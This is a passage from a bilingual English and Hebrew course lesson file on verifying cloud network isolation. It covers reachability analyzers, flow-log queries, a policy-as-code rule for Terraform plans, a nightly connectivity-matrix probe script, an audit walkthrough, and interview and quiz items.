      `<p>לפני חצי שנה הצוות סיים את פרויקט הבידוד. כל השכבות היו במקום, ומישהו הציג שקף ירוק. היום מבקר מבקש ממך להראות ש-dev לא מגיע ל-DB של פרודקשן. אתה מריץ בדיקה ליתר ביטחון, והיא מתחברת. אף אחד לא תקף כלום. הוסיפו peering בשביל מיגרציה, חוק של דיבאג נשאר מאחור, וכל שינוי נראה תמים ב-pull request שלו.</p>
<p>בידוד שאף אחד לא בודק נפתח עם הזמן. בשלב האחרון הזה תאסוף ארבעה סוגים של ראיות: מה הקונפיגורציה מאפשרת, מה באמת קרה, אילו שינויים רעים נעצרו ב-review, ומה בדיקה חיה רואה הלילה. בסוף, הטבלה משלב 0 הופכת ל-job שרץ לבד.</p>`
    ),
    analogy: T(
      "A bank vault is proven four ways: the architect's drawings are reviewed (static analysis), a red team tries the door every month (probes), cameras record who actually came in (flow logs), and no contractor may change a wall without a signed plan (policy-as-code). Skip any one and the vault slowly becomes a rumor.",
      "כספת של בנק מוכחת בארבע דרכים: בודקים את התוכניות של האדריכל (ניתוח סטטי), צוות אדום מנסה את הדלת כל חודש (probes), מצלמות מתעדות מי באמת נכנס (flow logs), ואף קבלן לא משנה קיר בלי תוכנית חתומה (policy-as-code). מדלגים על אחד מהם, והכספת הופכת לאט לשמועה."
    ),
    sections: [
      {
        h: T("Static analysis: the cloud does the math", "ניתוח סטטי: הענן עושה את המתמטיקה"),
        body: T(
          `<p>Start with the config, because it already contains the answer. Cloud analyzers read your routes, SGs, NACLs, endpoints and TGWs and compute whether a path <em>could</em> exist, without sending a packet. They prove negatives that probes can't, such as "no path from any dev ENI to any prod DB".</p>
<p>AWS Reachability Analyzer checks one specific path. You describe it, start an analysis and read the result. Here we ask the auditor's question, and the answer is in the last line:</p>
<pre># AWS Reachability Analyzer: one specific path
$ aws ec2 create-network-insights-path --source eni-0dev123 --destination eni-0proddb \\
    --protocol tcp --destination-port 5432 \\
    --query NetworkInsightsPath.NetworkInsightsPathId --output text
nip-0a1b2c3d
$ aws ec2 start-network-insights-analysis --network-insights-path-id nip-0a1b2c3d
$ aws ec2 describe-network-insights-analyses --network-insights-path-id nip-0a1b2c3d \\
    --query 'NetworkInsightsAnalyses[0].[Status,NetworkPathFound,Explanations[0].ExplanationCode]'
[ "succeeded", false, "NO_ROUTE_TO_DESTINATION" ]      # isolation holds</pre>
<p><code>false</code> says that there is no path, and the code next to it says why: there's no route. That is stronger than a timeout, which only tells you that one attempt failed.</p>
<p><strong>AWS Network Access Analyzer</strong> answers questions about <em>all</em> paths: "find every path from the internet gateway to anything outside the public subnets", or "find every path from dev VPCs to prod VPCs". Each finding is a concrete path you can fix.</p>
<p>The other clouds have similar tools. <strong>GCP Connectivity Tests</strong> (<code>gcloud network-management connectivity-tests create</code>) traces a path through firewall rules, routes and peering. In <strong>Azure Network Watcher</strong>, Connection troubleshoot tests real connectivity from a VM, and <code>az network watcher test-ip-flow</code> takes a specific 5-tuple (protocol, plus address and port on both sides) and tells you whether it's allowed and which NSG rule decided:</p>
<pre>$ az network watcher test-ip-flow -g rg-prod --vm vm-web-1 --direction Inbound \\
    --protocol TCP --local 10.30.1.4:1433 --remote 10.30.2.9:50000
{ "access": "Deny", "ruleName": "securityRules/DenyVnetInBound" }</pre>
<p>The rule that said no is <code>DenyVnetInBound</code>, the one we had to add ourselves in step 3.</p>
<p>An analyzer knows what is possible. It doesn't know whether anyone has tried.</p>`,
          `<p>מתחילים מהקונפיגורציה, כי התשובה כבר נמצאת בה. ה-analyzers של הענן קוראים את ה-routes, ה-SGs, ה-NACLs, ה-endpoints וה-TGWs שלך, ומחשבים אם מסלול <em>יכול</em> להתקיים, בלי לשלוח packet. הם מוכיחים שלילות שבדיקה חיה לא יכולה להוכיח, למשל "אין מסלול מאף ENI של dev לאף DB של prod".</p>
<p>הכלי AWS Reachability Analyzer בודק מסלול אחד מסוים. מתארים אותו, מתחילים ניתוח וקוראים את התוצאה. כאן אנחנו שואלים את השאלה של המבקר, והתשובה בשורה האחרונה:</p>
<pre># AWS Reachability Analyzer: one specific path
$ aws ec2 create-network-insights-path --source eni-0dev123 --destination eni-0proddb \\
    --protocol tcp --destination-port 5432 \\
    --query NetworkInsightsPath.NetworkInsightsPathId --output text
nip-0a1b2c3d
$ aws ec2 start-network-insights-analysis --network-insights-path-id nip-0a1b2c3d
$ aws ec2 describe-network-insights-analyses --network-insights-path-id nip-0a1b2c3d \\
    --query 'NetworkInsightsAnalyses[0].[Status,NetworkPathFound,Explanations[0].ExplanationCode]'
[ "succeeded", false, "NO_ROUTE_TO_DESTINATION" ]      # isolation holds</pre>
<p>הערך <code>false</code> אומר שאין מסלול, והקוד שלידו אומר למה: אין route. זה חזק יותר מ-timeout, שמספר רק שניסיון אחד נכשל.</p>
<p>הכלי <strong>AWS Network Access Analyzer</strong> עונה על שאלות לגבי <em>כל</em> המסלולים: "מצא כל מסלול מה-internet gateway לכל דבר מחוץ ל-subnets הציבוריים", או "מצא כל מסלול מ-VPC-ים של dev ל-VPC-ים של prod". כל ממצא הוא מסלול קונקרטי שאפשר לתקן.</p>
<p>בעננים האחרים יש כלים דומים. ב-GCP, הכלי <strong>Connectivity Tests</strong> (הפקודה <code>gcloud network-management connectivity-tests create</code>) עוקב אחרי מסלול דרך חוקי firewall, routes ו-peering. ב-Azure יש את <strong>Network Watcher</strong>: האפשרות Connection troubleshoot בודקת קישוריות אמיתית מ-VM, והפקודה <code>az network watcher test-ip-flow</code> מקבלת 5-tuple מסוים (פרוטוקול, וכתובת ו-port בכל צד) ואומרת אם הוא מותר ואיזה חוק NSG החליט:</p>
<pre>$ az network watcher test-ip-flow -g rg-prod --vm vm-web-1 --direction Inbound \\
    --protocol TCP --local 10.30.1.4:1433 --remote 10.30.2.9:50000
{ "access": "Deny", "ruleName": "securityRules/DenyVnetInBound" }</pre>
<p>החוק שאמר לא הוא <code>DenyVnetInBound</code>, זה שהיינו צריכים להוסיף בעצמנו בשלב 3.</p>
<p>ה-analyzer יודע מה אפשרי. הוא לא יודע אם מישהו ניסה.</p>`
        )
      },
      {
        h: T("Flow logs: what really happened", "Flow logs: מה באמת קרה"),
        body: T(
          `<p>That's what <strong>flow logs</strong> are for: they record the connections that really took place, or tried to. You have AWS VPC Flow Logs, Azure VNet flow logs (the successor to NSG flow logs, which are being retired), GCP VPC Flow Logs, and Hubble or Calico flow logs inside clusters.</p>
<p>Here are two lines from the log of the prod database. Compare the source address (<code>srcaddr</code>) and the action near the end:</p>
<pre># AWS VPC flow log, default format
# version account eni srcaddr dstaddr srcport dstport proto packets bytes start end action status
2 123456789012 eni-0proddb 10.40.3.17 10.20.64.10 51544 5432 6 3 180 1733821200 1733821260 REJECT OK
2 123456789012 eni-0proddb 10.20.17.5 10.20.64.10 40112 5432 6 42 9031 1733821200 1733821260 ACCEPT OK</pre>
<p>The first line is gold: something in <code>10.40.x</code> (the dev range) tried the prod DB and was rejected. Isolation held, but <em>why is dev trying</em>? It may be a misconfigured service, or someone exploring. The second line is the app tier doing its job.</p>
<p>Nobody reads flow logs line by line, so save three queries (in Athena, Log Analytics or BigQuery):</p>
<ul>
<li><strong>REJECTs into data subnets</strong>, grouped by source: misconfigurations and probing.</li>
<li><strong>ACCEPTs from unexpected sources</strong>: any accepted flow into data subnets from outside the app range is a policy gap.</li>
<li><strong>New external destinations</strong>: accepted egress to IPs never seen in the last 30 days.</li>
</ul>
<blockquote>⚠️ Production tip: flow logs are sampled/aggregated (AWS: 1-minute or 10-minute windows) and don't show payloads or hostnames. They prove reachability, not intent. Combine them with DNS query logs (step 7) to see <em>names</em>.</blockquote>
<p>The second query would have caught our forgotten peering, but only after it was in production. Can we catch it earlier?</p>`,
          `<p>בשביל זה יש <strong>flow logs</strong>: הם רושמים את החיבורים שבאמת קרו, או שניסו לקרות. ב-AWS יש VPC Flow Logs, ב-Azure יש VNet flow logs (היורשים של NSG flow logs, שיוצאים משימוש), ב-GCP יש VPC Flow Logs, ובתוך clusters יש flow logs של Hubble או של Calico.</p>
<p>הנה שתי שורות מהלוג של ה-DB של prod. השווה את כתובת המקור (<code>srcaddr</code>) ואת הפעולה שלקראת הסוף:</p>
<pre># AWS VPC flow log, default format
# version account eni srcaddr dstaddr srcport dstport proto packets bytes start end action status
2 123456789012 eni-0proddb 10.40.3.17 10.20.64.10 51544 5432 6 3 180 1733821200 1733821260 REJECT OK
2 123456789012 eni-0proddb 10.20.17.5 10.20.64.10 40112 5432 6 42 9031 1733821200 1733821260 ACCEPT OK</pre>
<p>השורה הראשונה היא זהב: משהו בטווח <code>10.40.x</code> (הטווח של dev) ניסה להגיע ל-DB של prod, ונדחה. הבידוד החזיק, אבל <em>למה dev מנסה</em>? זה יכול להיות שירות עם קונפיגורציה שגויה, או מישהו שמסתובב. השורה השנייה היא שכבת האפליקציה שעושה את העבודה שלה.</p>
<p>אף אחד לא קורא flow logs שורה אחרי שורה, אז שומרים שלוש שאילתות (ב-Athena, ב-Log Analytics או ב-BigQuery):</p>
<ul>
<li><strong>REJECTs לתוך subnets של data</strong>, מקובצים לפי מקור: קונפיגורציות שגויות וגישושים.</li>
<li><strong>ACCEPTs ממקורות לא צפויים</strong>: כל flow שהתקבל לתוך subnets של data מחוץ לטווח של האפליקציה הוא חור ב-policy.</li>
<li><strong>יעדים חיצוניים חדשים</strong>: egress שהתקבל לכתובות IP שלא נראו ב-30 הימים האחרונים.</li>
</ul>
<blockquote>⚠️ טיפ לפרודקשן: flow logs נדגמים או מצטברים בחלונות זמן (ב-AWS חלונות של דקה או 10 דקות) ולא מראים payloads או hostnames. הם מוכיחים reachability, לא כוונה. משלבים אותם עם DNS query logs (שלב 7) כדי לראות <em>שמות</em>.</blockquote>
<p>השאילתה השנייה הייתה תופסת את ה-peering ששכחו, אבל רק אחרי שהוא כבר בפרודקשן. אפשר לתפוס אותו מוקדם יותר?</p>`
        )
      },
      {
        h: T("Before and after the merge: policy-as-code and probes", "לפני ה-merge ואחריו: policy-as-code ובדיקות רציפות"),
        body: T(
          `<p>Analyzers and logs find problems after deploy. <strong>Policy-as-code</strong> stops them at review time: a small program reads the Terraform plan and fails the pull request. This rule, written in Rego for OPA, looks for a security group rule open to the whole internet. All three conditions must hold for the rule to fire:</p>
<pre># OPA / Conftest on a Terraform plan (rego, excerpt)
package network
deny contains msg if {
  r := input.resource_changes[_]
  r.type == "aws_vpc_security_group_ingress_rule"
  r.change.after.cidr_ipv4 == "0.0.0.0/0"
  not startswith(r.change.after.security_group_id, "sg-publiclb")
  msg := sprintf("%s: 0.0.0.0/0 ingress on a non-LB security group", [r.address])
}

$ terraform show -json plan.out &gt; plan.json &amp;&amp; conftest test plan.json -p policy/
FAIL - plan.json - network - aws_vpc_security_group_ingress_rule.debug: 0.0.0.0/0 ingress on a non-LB security group</pre>
<p>The plan contained a debug rule open to <code>0.0.0.0/0</code> on a group that isn't a public load balancer, and the build failed with the exact resource name. The prefix <code>sg-publiclb</code> is a stand-in: real group ids are random, so in your own policy list the allowed groups or resource addresses.</p>
<p>Similar tools are Checkov and tfsec/Trivy for IaC, and Kyverno or Gatekeeper in Kubernetes ("every namespace must have a default-deny NetworkPolicy", "no Service of type LoadBalancer without the internal annotation"). Changes that bypass Terraform need cloud-native guardrails: AWS Config rules, Azure Policy, GCP Organization Policy.</p>
<p>All of these check the config. To check reality as well, keep the <strong>connectivity matrix</strong> from step 0 alive as a test suite: a scheduled job, nightly and after every network change, that runs each row from the right source and fails on any surprise. Here it is as a file. Count how many rows expect <code>deny</code>:</p>
<pre># matrix.tsv: from_context   target                 port  expect
shop/app=checkout           ledger.payments        8080  allow
shop/app=random             ledger.payments        8080  deny
marketing/any               ledger.payments        8080  deny
payments/app=ledger         10.20.64.10            5432  allow
shop/app=checkout           169.254.169.254        80    deny
shop/app=checkout           example.org            443   deny</pre>
<p>Four out of six. That's intended: the allow rows prove that the application works, and the deny rows prove that the walls do.</p>
<p>You now have all the tools. Before we automate the matrix, let's use them once by hand on a system you've never seen.</p>`,
          `<p>Analyzers ולוגים מוצאים בעיות אחרי deploy. <strong>Policy-as-code</strong> עוצר אותן בזמן ה-review: תוכנית קטנה קוראת את ה-plan של Terraform ומכשילה את ה-pull request. החוק הזה, שכתוב ב-Rego עבור OPA, מחפש חוק של security group שפתוח לכל האינטרנט. כדי שהחוק יופעל, כל שלושת התנאים צריכים להתקיים:</p>
<pre># OPA / Conftest on a Terraform plan (rego, excerpt)
package network
deny contains msg if {
  r := input.resource_changes[_]
  r.type == "aws_vpc_security_group_ingress_rule"
  r.change.after.cidr_ipv4 == "0.0.0.0/0"
  not startswith(r.change.after.security_group_id, "sg-publiclb")
  msg := sprintf("%s: 0.0.0.0/0 ingress on a non-LB security group", [r.address])
}

$ terraform show -json plan.out &gt; plan.json &amp;&amp; conftest test plan.json -p policy/
FAIL - plan.json - network - aws_vpc_security_group_ingress_rule.debug: 0.0.0.0/0 ingress on a non-LB security group</pre>
<p>ב-plan היה חוק דיבאג שפתוח ל-<code>0.0.0.0/0</code> על group שהוא לא load balancer ציבורי, וה-build נכשל עם השם המדויק של המשאב. הקידומת <code>sg-publiclb</code> היא רק ממלאת מקום: מזהים אמיתיים של groups הם אקראיים, אז ב-policy שלך רשום את ה-groups המותרים או את הכתובות של המשאבים ב-Terraform.</p>
<p>כלים דומים הם Checkov ו-tfsec/Trivy ל-IaC, ו-Kyverno או Gatekeeper ב-Kubernetes ("לכל namespace חייבת להיות NetworkPolicy של default deny", "אסור Service מסוג LoadBalancer בלי ה-annotation של internal"). שינויים שעוקפים את Terraform צריכים מעקות מובנים של הענן: AWS Config rules, Azure Policy או GCP Organization Policy.</p>
<p>כל אלה בודקים את הקונפיגורציה. כדי לבדוק גם את המציאות, שומרים את ה-<strong>connectivity matrix</strong> משלב 0 חיה בתור חבילת בדיקות: job מתוזמן, כל לילה ואחרי כל שינוי רשת, שמריץ כל שורה מהמקור הנכון ונכשל על כל הפתעה. ככה היא נראית כקובץ. ספור כמה שורות מצפות ל-<code>deny</code>:</p>
<pre># matrix.tsv: from_context   target                 port  expect
shop/app=checkout           ledger.payments        8080  allow
shop/app=random             ledger.payments        8080  deny
marketing/any               ledger.payments        8080  deny
payments/app=ledger         10.20.64.10            5432  allow
shop/app=checkout           169.254.169.254        80    deny
shop/app=checkout           example.org            443   deny</pre>
<p>ארבע מתוך שש. זה מכוון: שורות ה-allow מוכיחות שהאפליקציה עובדת, ושורות ה-deny מוכיחות שהקירות עובדים.</p>
<p>עכשיו יש לך את כל הכלים. לפני שהופכים את ה-matrix לאוטומטית, נשתמש בהם פעם אחת ביד על מערכת שלא ראית אף פעם.</p>`
        )
      },
      {
        h: T("Walkthrough: audit a VPC in one afternoon", "תרגיל מלא: audit ל-VPC בצהריים אחד"),
        body: T(
          `<p>You inherit an AWS account and are asked "is prod isolated?". Work from the outside in, in the same order as the series. Each step is a question from one of the previous lessons:</p>
<ol>
<li><strong>Accounts (step 0)</strong>: is prod in its own account? Run <code>aws organizations list-accounts</code>, then list the SCPs. A shared prod/dev account is finding #1.</li>
<li><strong>Routes (step 2)</strong>: dump every route table. Is there a data subnet with <code>0.0.0.0/0</code>? A TGW route table shared by prod and dev? A peering to a dev VPC?</li>
<li><strong>Public exposure</strong>: run a Network Access Analyzer scope of "internet gateway to any ENI not in public subnets". Add <code>describe-security-groups</code> filtered on <code>0.0.0.0/0</code>, and RDS instances with <code>PubliclyAccessible=true</code>.</li>
<li><strong>SGs (step 3)</strong>: look for rules using the VPC CIDR or <code>10.0.0.0/8</code>, app SGs with unrestricted egress, and unused "debug" SGs still attached.</li>
<li><strong>Cluster (step 4)</strong>: run <code>kubectl get networkpolicy -A</code>, note namespaces with none, and do the CNI enforcement test in a scratch namespace.</li>
<li><strong>Private access (step 5)</strong>: do S3/ECR/STS go through endpoints? Do the endpoints have policies? Are storage accounts or buckets publicly reachable?</li>
<li><strong>L7 (step 6)</strong>: is the mesh in STRICT mode? Are there namespaces without AuthorizationPolicy? Is the WAF in Count mode forever?</li>
<li><strong>Egress (step 7)</strong>: from a prod Pod, <code>curl https://example.org</code>. Are there instances with IMDSv1? Is there a DNS firewall?</li>
<li><strong>Evidence (step 8)</strong>: are flow logs enabled on all VPCs? Is there a saved query for REJECTs into data subnets, and a connectivity matrix in CI?</li>
</ol>
<p>Write the findings as <strong>paths</strong>, not settings. "SG too open" doesn't tell anyone what to do. Compare it with "an attacker in the dev EKS cluster can reach prod Postgres on 5432 via TGW route table <code>tgw-rtb-shared</code> and SG rule <code>sgr-0abc</code> (allows 10.0.0.0/8)". A path tells the reader exactly what the risk is and which one change closes it.</p>
<p>An audit like this is true on the day you did it. What keeps it true tomorrow is the job.</p>`,
          `<p>קיבלת בירושה AWS account ושואלים אותך "האם prod מבודד?". עובדים מבחוץ פנימה, באותו סדר של הסדרה. כל צעד הוא שאלה מאחד השיעורים הקודמים:</p>
<ol>
<li><strong>Accounts (שלב 0)</strong>: האם prod נמצא ב-account משלו? הרץ <code>aws organizations list-accounts</code>, ואז הצג את ה-SCPs. כש-prod ו-dev חולקים account, זה ממצא מספר 1.</li>
<li><strong>Routes (שלב 2)</strong>: הוצא את כל ה-route tables. יש subnet של data עם <code>0.0.0.0/0</code>? יש route table ב-TGW שמשותפת ל-prod ול-dev? יש peering ל-VPC של dev?</li>
<li><strong>חשיפה ציבורית</strong>: הרץ ב-Network Access Analyzer scope של "internet gateway לכל ENI שלא ב-subnets ציבוריים". הוסף <code>describe-security-groups</code> עם סינון על <code>0.0.0.0/0</code>, ו-RDS instances עם <code>PubliclyAccessible=true</code>.</li>
<li><strong>SGs (שלב 3)</strong>: חפש חוקים שמשתמשים ב-CIDR של ה-VPC או ב-<code>10.0.0.0/8</code>, SGs של אפליקציה עם egress בלי הגבלה, ו-SGs של "דיבאג" שכבר לא בשימוש אבל עדיין מחוברים.</li>
<li><strong>Cluster (שלב 4)</strong>: הרץ <code>kubectl get networkpolicy -A</code>, רשום namespaces בלי אף policy, ועשה את בדיקת האכיפה של ה-CNI ב-namespace זמני.</li>
<li><strong>גישה פרטית (שלב 5)</strong>: האם S3, ECR ו-STS עוברים דרך endpoints? יש ל-endpoints policies? יש storage accounts או buckets שנגישים מהאינטרנט?</li>
<li><strong>L7 (שלב 6)</strong>: ה-mesh במצב STRICT? יש namespaces בלי AuthorizationPolicy? ה-WAF תקוע במצב Count לתמיד?</li>
<li><strong>Egress (שלב 7)</strong>: מתוך Pod של prod, הרץ <code>curl https://example.org</code>. יש instances עם IMDSv1? יש DNS firewall?</li>
<li><strong>ראיות (שלב 8)</strong>: האם flow logs מופעלים בכל ה-VPC-ים? יש שאילתה שמורה ל-REJECTs לתוך subnets של data, ו-connectivity matrix ב-CI?</li>
</ol>
<p>את הממצאים כותבים בתור <strong>מסלולים</strong>, לא בתור הגדרות. "ה-SG פתוח מדי" לא אומר לאף אחד מה לעשות. השווה את זה ל"תוקף ב-cluster ה-EKS של dev יכול להגיע ל-Postgres של prod על 5432, דרך ה-route table של ה-TGW בשם <code>tgw-rtb-shared</code> ודרך חוק ה-SG <code>sgr-0abc</code> (שמרשה 10.0.0.0/8)". מסלול אומר לקורא בדיוק מה הסיכון, ואיזה שינוי אחד סוגר אותו.</p>
<p>Audit כזה נכון ליום שבו עשית אותו. מה ששומר עליו נכון גם מחר הוא ה-job.</p>`
        )
      },
      {
        h: T("Prove it: the matrix as a CI job", "להוכיח שזה עובד: ה-matrix בתור job ב-CI"),
        body: T(
          `<p>Here is a minimal runner for the matrix. For each row it starts a probe Pod with the source's namespace and labels, tries the target, and compares the result with the expectation. Any mismatch fails the job:</p>
<pre>#!/usr/bin/env bash
# isolation-matrix.sh: run nightly and after every network change
set -u; fail=0
while read -r ctx target port expect; do
  case "$ctx" in \\#*|"") continue ;; esac
  ns=\${ctx%%/*}; sel=\${ctx#*/}
  labels=""; [ "$sel" != "any" ] &amp;&amp; labels="--labels=$sel"
  if kubectl run "iso-$RANDOM" -n "$ns" $labels --rm -i --restart=Never --quiet \\
       --image=nicolaka/netshoot -- nc -z -w 3 "$target" "$port" &lt;/dev/null &gt;/dev/null 2&gt;&amp;1
  then got=allow; else got=deny; fi
  if [ "$got" = "$expect" ]; then echo "ok   $ctx -&gt; $target:$port ($got)"
  else echo "FAIL $ctx -&gt; $target:$port expected $expect got $got"; fail=1; fi
done &lt; matrix.tsv
exit $fail</pre>
<p>A small detail matters here: <code>&lt;/dev/null</code> after <code>nc</code>. <code>kubectl run -i</code> reads standard input, and inside this loop standard input is the matrix file. Without it, the first probe would swallow the remaining rows and the job would pass after one test.</p>
<p>This is part of the output on a night when something changed:</p>
<pre>ok   shop/app=checkout -&gt; ledger.payments:8080 (allow)
ok   shop/app=random -&gt; ledger.payments:8080 (deny)
FAIL marketing/any -&gt; ledger.payments:8080 expected deny got allow
ok   shop/app=checkout -&gt; 169.254.169.254:80 (deny)</pre>
<p>That <code>FAIL</code> line is the whole point: someone added a policy that opened payments to marketing, and you found out from a test, not from an incident. Note one weakness too. The script records <code>deny</code> for any failure, including an image that couldn't be pulled. The allow rows protect you here: if the probes themselves are broken, those rows fail.</p>
<p>Run the cloud-level equivalent (Reachability Analyzer paths or Network Access Analyzer scopes) in the same pipeline, and alert on new flow-log REJECTs into data subnets. Now isolation is a property you <em>measure</em>, not one you hope for.</p>
<p>When the auditor comes back, you don't need a green slide. You have an analyzer result, flow logs, a policy that blocks bad changes, and last night's run. That's also the end of the series: from <a href="#/lesson/iso-0-map">the map in step 0</a> to a job that checks it every night. To design this for a whole organization, continue to <a href="#/lesson/pr-network-isolation-deep">network isolation at principal level</a>.</p>`,
          `<p>הנה runner מינימלי ל-matrix. לכל שורה הוא מרים Pod בדיקה עם ה-namespace וה-labels של המקור, מנסה להגיע ליעד, ומשווה את התוצאה לציפייה. כל אי-התאמה מכשילה את ה-job:</p>
<pre>#!/usr/bin/env bash
# isolation-matrix.sh: run nightly and after every network change
set -u; fail=0
while read -r ctx target port expect; do
  case "$ctx" in \\#*|"") continue ;; esac
  ns=\${ctx%%/*}; sel=\${ctx#*/}
  labels=""; [ "$sel" != "any" ] &amp;&amp; labels="--labels=$sel"
  if kubectl run "iso-$RANDOM" -n "$ns" $labels --rm -i --restart=Never --quiet \\
       --image=nicolaka/netshoot -- nc -z -w 3 "$target" "$port" &lt;/dev/null &gt;/dev/null 2&gt;&amp;1
  then got=allow; else got=deny; fi
  if [ "$got" = "$expect" ]; then echo "ok   $ctx -&gt; $target:$port ($got)"
  else echo "FAIL $ctx -&gt; $target:$port expected $expect got $got"; fail=1; fi
done &lt; matrix.tsv
exit $fail</pre>
<p>יש כאן פרט קטן וחשוב: <code>&lt;/dev/null</code> אחרי <code>nc</code>. הפקודה <code>kubectl run -i</code> קוראת את הקלט הסטנדרטי, ובתוך הלולאה הזו הקלט הסטנדרטי הוא קובץ ה-matrix. בלי הפרט הזה, הבדיקה הראשונה הייתה בולעת את שאר השורות, וה-job היה עובר אחרי בדיקה אחת.</p>
<p>זה חלק מהפלט בלילה שבו משהו השתנה:</p>
<pre>ok   shop/app=checkout -&gt; ledger.payments:8080 (allow)
ok   shop/app=random -&gt; ledger.payments:8080 (deny)
FAIL marketing/any -&gt; ledger.payments:8080 expected deny got allow
ok   shop/app=checkout -&gt; 169.254.169.254:80 (deny)</pre>
<p>שורת ה-<code>FAIL</code> הזו היא כל העניין: מישהו הוסיף policy שפתח את payments ל-marketing, וגילית את זה מבדיקה, לא מאירוע. שים לב גם לחולשה אחת. הסקריפט רושם <code>deny</code> על כל כישלון, גם כשפשוט לא הצליחו למשוך את ה-image. כאן מגינות עליך שורות ה-allow: אם הבדיקות עצמן שבורות, השורות האלה נכשלות.</p>
<p>מריצים באותו pipeline גם את המקבילה ברמת הענן (מסלולים ב-Reachability Analyzer או scopes ב-Network Access Analyzer), ומתריעים על REJECTs חדשים ב-flow logs לתוך subnets של data. עכשיו בידוד הוא תכונה ש<em>מודדים</em>, לא תכונה שמקווים לה.</p>
<p>כשהמבקר חוזר, אתה לא צריך שקף ירוק. יש לך תוצאה של analyzer, יש flow logs, יש policy שחוסם שינויים רעים, ויש את ההרצה של אמש. זה גם סוף הסדרה: מ<a href="#/lesson/iso-0-map">המפה בשלב 0</a> ועד job שבודק אותה כל לילה. כדי לתכנן את זה לארגון שלם, המשך ל<a href="#/lesson/pr-network-isolation-deep">שיעור על בידוד רשת ברמת principal</a>.</p>`
        )
      }
    ],
    diagram: `   change (PR) --> [policy-as-code: conftest / checkov / kyverno] --X block bad rule
        |
     deploy --> [static analysis: Reachability / Network Access Analyzer / test-ip-flow]
        |
     nightly --> [probe matrix: allow rows must pass, deny rows must time out]
        |
     always  --> [flow logs + DNS logs: REJECTs into data subnets, new egress dests] --> alert
   isolation = measured continuously, not assumed`,
    handsOn: [
      { cmd: "aws ec2 create-network-insights-path --source <dev-eni> --destination <prod-db-eni> --protocol tcp --destination-port 5432", what: T("Define a path that must NOT exist, then start an analysis; NetworkPathFound must be false.", "להגדיר מסלול שאסור שיתקיים, ואז להתחיל ניתוח; NetworkPathFound חייב להיות false.") },
      { cmd: "az network watcher test-ip-flow -g rg-prod --vm vm-db-1 --direction Inbound --protocol TCP --local 10.30.2.4:1433 --remote 10.30.9.9:50000", what: T("Azure: ask which NSG rule decides a specific flow; expect Deny from an unexpected source.", "Azure: לשאול איזה חוק NSG מחליט על flow ספציפי; מצפים ל-Deny ממקור לא צפוי.") },
      { cmd: "conftest test plan.json -p policy/", what: T("Run network guardrails against a Terraform plan in CI, before anything reaches the cloud.", "להריץ מעקות רשת מול plan של Terraform ב-CI, לפני שמשהו מגיע לענן.") },
      { cmd: "./isolation-matrix.sh", what: T("Run the connectivity matrix: every allow row passes, every deny row times out, otherwise the job fails.", "להריץ את ה-connectivity matrix: כל שורת allow עוברת, כל שורת deny נגמרת ב-timeout, אחרת ה-job נכשל.") }
    ],
    mnemonic: T(
      "\"Math, probes, logs, gates\": analyzers prove what's possible, probes prove what works, flow logs prove what happened, policy-as-code stops what shouldn't merge.",
      "\"מתמטיקה, probes, לוגים, שערים\": analyzers מוכיחים מה אפשרי, probes מוכיחים מה עובד, flow logs מוכיחים מה קרה, ו-policy-as-code עוצר את מה שלא אמור להיכנס."
    ),
    pitfalls: [
      T("Testing only the allowed paths ('the app works'). Isolation is proven by the deny rows, the tests that must fail.", "לבדוק רק את המסלולים המותרים ('האפליקציה עובדת'). בידוד מוכיחים עם שורות ה-deny, הבדיקות שחייבות להיכשל."),
      T("Flow logs enabled but never queried. Without saved queries and alerts they are a storage bill, not a control.", "Flow logs מופעלים ואף אחד לא מתשאל אותם. בלי שאילתות שמורות והתראות הם חשבון אחסון, לא בקרה."),
      T("Running the audit once. Networks drift with every PR; the matrix and analyzers must run continuously.", "להריץ את ה-audit פעם אחת. רשתות זזות עם כל PR; ה-matrix וה-analyzers צריכים לרוץ כל הזמן."),
      T("Writing audit findings as settings ('SG too open') instead of paths. Owners can't judge the risk or the fix.", "לכתוב ממצאי audit בתור הגדרות ('ה-SG פתוח מדי') במקום בתור מסלולים. הבעלים לא יכולים להעריך את הסיכון או את התיקון.")
    ],
    interview: [
      {
        q: T("How do you prove to an auditor that dev cannot reach production databases?", "איך מוכיחים למבקר ש-dev לא יכול להגיע למסדי הנתונים של prod?"),
        a: T("Static: Network Access Analyzer scope 'any dev ENI to any prod data ENI' with zero findings, plus account separation and TGW route tables. Dynamic: scheduled probes from dev to prod DB endpoints that must time out, with results stored. Historical: flow logs showing no ACCEPTs from dev ranges into data subnets over the period. Preventive: policy-as-code in CI that blocks peering or broad CIDR rules. Four kinds of evidence, all continuous.", "סטטי: scope ב-Network Access Analyzer של 'כל ENI של dev לכל ENI של data ב-prod' עם אפס ממצאים, ועוד הפרדת accounts ו-route tables ב-TGW. דינמי: probes מתוזמנים מ-dev ל-endpoints של DB ב-prod שחייבים להיגמר ב-timeout, עם שמירת התוצאות. היסטורי: flow logs שמראים שאין ACCEPTs מטווחי dev לתוך subnets של data לאורך התקופה. מונע: policy-as-code ב-CI שחוסם peering או חוקי CIDR רחבים. ארבעה סוגי ראיות, כולם רציפים.")
      },
      {
        q: T("Reachability Analyzer says no path, but a probe connects. What do you check?", "Reachability Analyzer אומר שאין מסלול, אבל probe מצליח להתחבר. מה בודקים?"),
        a: T("Whether you analyzed the same source and destination (ENI vs a different replica, a NAT or proxy in between), whether the probe really ran where you think (VPN, a different account, a hostNetwork Pod), components the analyzer doesn't model (third-party appliances, on-prem routes, overlays inside the cluster), and DNS resolving to a different target than the analyzed ENI.", "האם ניתחת את אותו מקור ויעד (ENI מול replica אחר, NAT או proxy באמצע), האם ה-probe באמת רץ איפה שאתה חושב (VPN, account אחר, Pod עם hostNetwork), רכיבים שה-analyzer לא ממדל (appliances של צד שלישי, routes של on-prem, overlays בתוך ה-cluster), ו-DNS שמחזיר יעד אחר מה-ENI שניתחת.")
      }
    ],
    quiz: [
      {
        q: T("A flow log shows REJECT from 10.40.3.17 (dev range) to the prod DB on 5432. What does it mean?", "flow log מראה REJECT מ-10.40.3.17 (טווח של dev) ל-DB של prod על 5432. מה זה אומר?"),
        options: [T("Isolation failed", "הבידוד נכשל"), T("Isolation held, but something in dev is trying to reach prod: investigate why", "הבידוד החזיק, אבל משהו ב-dev מנסה להגיע ל-prod: צריך לחקור למה"), T("The DB is down", "ה-DB למטה"), T("Flow logs are misconfigured", "ה-flow logs מוגדרים לא נכון")],
        answer: 1,
        explain: T("REJECT means a wall stopped it. The interesting question is why the attempt exists: a misconfigured service or someone probing.", "REJECT אומר שקיר עצר את זה. השאלה המעניינת היא למה הניסיון קיים: שירות עם קונפיגורציה שגויה, או מישהו שמגשש.")
      },
      {
